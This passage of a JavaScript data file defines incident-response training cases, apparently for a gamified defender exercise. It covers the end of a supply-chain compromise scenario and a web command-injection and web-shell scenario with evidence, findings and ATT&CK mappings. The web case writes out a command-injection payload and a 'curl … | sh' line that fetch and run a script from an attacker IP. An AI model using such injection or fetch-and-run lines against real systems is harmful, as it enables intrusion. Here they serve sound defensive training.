    { id: "e1", time: "02:10", source: "Patch", host: "fleet", event: "UPDATE", detail: "OrionMonitor auto-updated to v8.4.1 on 200 hosts", iocs: ["agent", "fleet"], sev: "a", finding: "f1" },
    { id: "e2", time: "02:24", source: "S1", host: "build", event: "DETECT", detail: "OrionMonitor.exe → rundll32.exe with no DLL arg", iocs: ["build"], sev: "r", finding: "f3" },
    { id: "e3", time: "02:24", source: "Firewall", host: "build", event: "ALLOW", detail: "TLS to orion-cdn-update[.]com:443, 30m sleep", iocs: ["c2", "build"], sev: "r", finding: "f4" },
    { id: "e4", time: "—", source: "PKI", host: "—", event: "CERT", detail: "Signing cert issued 6 days ago by a CA the vendor never used", iocs: ["cert", "agent"], sev: "o", finding: "f2" },
  ],
  findings: [
    { id: "f1", q: "How did it arrive?", answer: "Pushed to 200 hosts through the vendor's legitimate auto-update channel — a supply-chain compromise.", category: "Initial Access", evidence: ["e1"], xp: 15 },
    { id: "f2", q: "Why did it slip past?", answer: "It's validly signed — but the certificate is 6 days old from a CA the vendor has never used. That's the tell, not the binary behavior.", category: "Defense Evasion", evidence: ["e4"], xp: 20 },
    { id: "f3", q: "What's the malicious behavior?", answer: "The agent spawns rundll32 with no DLL argument — a proxy-execution red flag.", category: "Execution", evidence: ["e2"], xp: 15 },
    { id: "f4", q: "Where's it calling?", answer: "orion-cdn-update[.]com over TLS with a 30-minute sleep.", category: "C2", evidence: ["e3"], xp: 10 },
  ],
};

const web = {
  id: "web", codename: "OPEN WINDOW", title: "Web RCE + Web Shell · WEB-PROD-02", org: "Brightwave Media",
  summary: "A WAF + host correlation caught an OS-command payload to an export endpoint, then w3wp spawned cmd → whoami and an info.aspx web shell appeared.",
  brief: "WEB-PROD-02 is one of four load-balanced nodes. Pulling it is fine — if you're sure the other three aren't also owned. Marketing is mid-campaign; downtime escalates to the CTO.",
  severity: { score: "7.9", label: "HIGH", frac: .79, color: "var(--orange)" },
  stats: [{ k: "Vector", v: "Cmd inject", i: "var(--orange)" }, { k: "Web shell", v: "info.aspx", i: "var(--red)" }, { k: "Nodes", v: "1 of 4?", i: "var(--amber)" }, { k: "Attacker", v: "45.13.2.9", i: "var(--cyan)" }],
  entities: [
    { id: "web2", type: "host", label: "WEB-PROD-02", sub: "Web node", risk: "critical", meta: { note: "Confirmed compromised" } },
    { id: "others", type: "host", label: "WEB-PROD-01/03/04", sub: "Sibling nodes", risk: "med", meta: { note: "Check for shells" } },
    { id: "ip", type: "ip", label: "45.13.2.9", sub: "Attacker", risk: "critical", meta: { ua: "python-requests" } },
    { id: "shell", type: "file", label: "info.aspx", sub: "Web shell", risk: "critical", meta: { path: "C:\\inetpub\\wwwroot\\" } },
    { id: "endpoint", type: "file", label: "/api/v2/report/export", sub: "Vuln endpoint", risk: "high", meta: { note: "fmt param → shell" } },
  ],
  processTree: { pid: 3000, name: "w3wp.exe", args: "DefaultAppPool", signed: true, children: [
    { pid: 3120, name: "cmd.exe", args: "/c whoami", signed: true, bad: true, technique: "T1059.003", children: [
      { pid: 3210, name: "curl/sh", args: "http://45.13.2.9/s.sh | sh", signed: false, bad: true, technique: "T1105", children: [
        { pid: 3300, name: "info.aspx", args: "web shell dropped", signed: false, bad: true, technique: "T1505.003" } ] } ] } ] },
  attackChain: [
    { stage: "Initial Access", technique: "T1190", title: "Command injection", detail: "fmt param of /api/v2/report/export passed unsanitized to a shell.", status: "confirmed", entityIds: ["endpoint", "web2"] },
    { stage: "Execution", technique: "T1059.003", title: "w3wp → cmd", detail: "Web worker spawns cmd.exe whoami 8s after the payload.", status: "confirmed", entityIds: ["web2"] },
    { stage: "Ingress", technique: "T1105", title: "Tool transfer", detail: "curl pulls s.sh from 45.13.2.9.", status: "confirmed", entityIds: ["ip"] },
    { stage: "Persistence", technique: "T1505.003", title: "Web shell", detail: "info.aspx dropped to wwwroot.", status: "confirmed", entityIds: ["shell"] },
    { stage: "Scope", technique: "—", title: "Sibling nodes?", detail: "Are WEB-PROD-01/03/04 also compromised? Unverified.", status: "unknown", entityIds: ["others"] },
  ],
  network: { zones: [{ id: "internet", label: "INTERNET", x: 50, color: "var(--red)" }, { id: "lb", label: "LOAD BALANCER", x: 300, color: "var(--cyan)" }, { id: "web", label: "WEB TIER", x: 560, color: "var(--orange)" }],
    nodes: [
      { id: "nip", entity: "ip", label: "45.13.2.9", zone: "internet", y: 150, compromised: true, kind: "ip" },
      { id: "nlb", entity: "endpoint", label: "/report/export", zone: "lb", y: 150, compromised: false, kind: "file" },
      { id: "nweb2", entity: "web2", label: "WEB-PROD-02", zone: "web", y: 90, compromised: true, kind: "host" },
      { id: "nothers", entity: "others", label: "01/03/04", zone: "web", y: 220, compromised: false, kind: "host" } ],
    edges: [{ from: "nip", to: "nlb", label: "payload", malicious: true }, { from: "nlb", to: "nweb2", label: "routed", malicious: true }, { from: "nlb", to: "nothers", label: "also routed?", malicious: false }] },
  evidence: [
    { id: "e1", time: "11:20:02", source: "WAF", host: "web2", event: "POST", detail: "POST /api/v2/report/export?fmt=pdf;curl 45.13.2.9/s.sh|sh", iocs: ["endpoint", "ip"], sev: "r", finding: "f1" },
    { id: "e2", time: "11:20:10", source: "Sysmon", host: "web2", event: "1", detail: "w3wp.exe → cmd.exe /c whoami", iocs: ["web2"], sev: "r", finding: "f2" },
    { id: "e3", time: "11:20:40", source: "Sysmon", host: "web2", event: "11", detail: "File created C:\\inetpub\\wwwroot\\info.aspx (web shell)", iocs: ["web2", "shell"], sev: "r", finding: "f3" },
    { id: "e4", time: "11:21:00", source: "LB", host: "—", event: "ROUTE", detail: "Same export endpoint served by all 4 nodes — check 01/03/04", iocs: ["others"], sev: "a", finding: "f4" },
  ],
  findings: [
    { id: "f1", q: "How did they get RCE?", answer: "OS-command injection via the fmt parameter of /api/v2/report/export, passed unsanitized to a shell.", category: "Initial Access", evidence: ["e1"], xp: 15 },
    { id: "f2", q: "What did they run?", answer: "w3wp spawned cmd whoami, then curled s.sh from 45.13.2.9.", category: "Execution", evidence: ["e2"], xp: 10 },
    { id: "f3", q: "How do they persist?", answer: "An info.aspx web shell dropped to wwwroot.", category: "Persistence", evidence: ["e3"], xp: 15 },
    { id: "f4", q: "What's the blast radius?", answer: "The vulnerable endpoint is served by all 4 nodes — 01/03/04 must be checked for the same shell before declaring scope.", category: "Scope", evidence: ["e4"], xp: 20 },
  ],
};

export const CASES_EXTRA = { apt, cloud, insider, supply_chain, web };
